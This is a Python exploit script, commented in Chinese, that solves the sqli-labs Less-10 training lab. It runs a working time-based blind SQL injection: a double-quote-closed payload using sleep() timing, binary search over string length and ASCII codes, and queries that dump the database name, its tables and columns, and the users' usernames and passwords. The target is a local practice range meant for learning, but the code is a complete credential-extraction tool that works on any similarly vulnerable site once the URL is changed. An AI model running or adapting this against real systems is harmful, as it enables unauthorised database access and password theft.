#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""sqli-labs Less-10 时间盲注脚本（仅用于本地靶场）

原理：本关是双引号字符型时间盲注，第 29 行在输入两边拼了双引号：
    $id = '"' . $id . '"';
    $sql = "SELECT * FROM users WHERE id=$id LIMIT 0,1";
所以闭合符号是 "，不是 '。页面 if/else 两个分支都显示 You are in...........，
可见文本永远分不出真假，只能靠响应耗时判断：
    1" and if((expr),sleep(0.15),0) --+

与 Less-9 脚本相比，只改了 BASE 和 cond() 里 payload 的闭合符（' → "），
另外 cond() 判假时复测一次（假请求只需几毫秒，成本很低），
避免偶发一次漏延时导致单字符误判；length_of() / char_at() / dump() 完全复用。

运行：python3 Less-10-blind.py
"""
import time
import urllib.parse
import urllib.request

BASE = "http://localhost/sqli-labs/Less-10/?id="
DELAY = 0.15      # 条件为真时 sleep 的秒数
THRESHOLD = 0.08  # 单次请求耗时超过该值即判为“真”


def cond(expr):
    """发送 1" and if((expr),sleep(DELAY),0) --+，按耗时返回条件真假。

    判假时复测一次：真请求约 0.15s 一次命中；假请求只要几毫秒，复测开销很小，
    但能避免偶发漏延时把真条件误判成假（曾出现单字符 @ 代替 A）。
    """
    payload = '1" and if((%s),sleep(%s),0) --+' % (expr, DELAY)
    url = BASE + urllib.parse.quote(payload, safe="+")
    for _ in range(2):
        t0 = time.perf_counter()
        with urllib.request.urlopen(url, timeout=15) as resp:
            resp.read()
        if time.perf_counter() - t0 >= THRESHOLD:
            return True
    return False


def length_of(expr, max_len=1024):
    """二分猜 expr 的长度。"""
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi) // 2
        if cond("length((%s))>%d" % (expr, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo


def char_at(expr, pos):
    """二分猜 expr 第 pos 个字符的 ASCII 码（32~126）。"""
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if cond("ascii(substr((%s),%d,1))>%d" % (expr, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def dump(expr):
    """先把整串长度问出来，再逐位问出每个字符。"""
    n = length_of(expr)
    out = "".join(char_at(expr, i) for i in range(1, n + 1))
    print("[%s]\n  -> %s" % (expr, out), flush=True)
    return out


if __name__ == "__main__":
    t0 = time.time()
    dump("database()")
    dump("select group_concat(table_name) from information_schema.tables where table_schema=database()")
    dump("select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'")
    dump("select group_concat(username,0x3a,password) from users")
    print("elapsed %.1fs" % (time.time() - t0), flush=True)
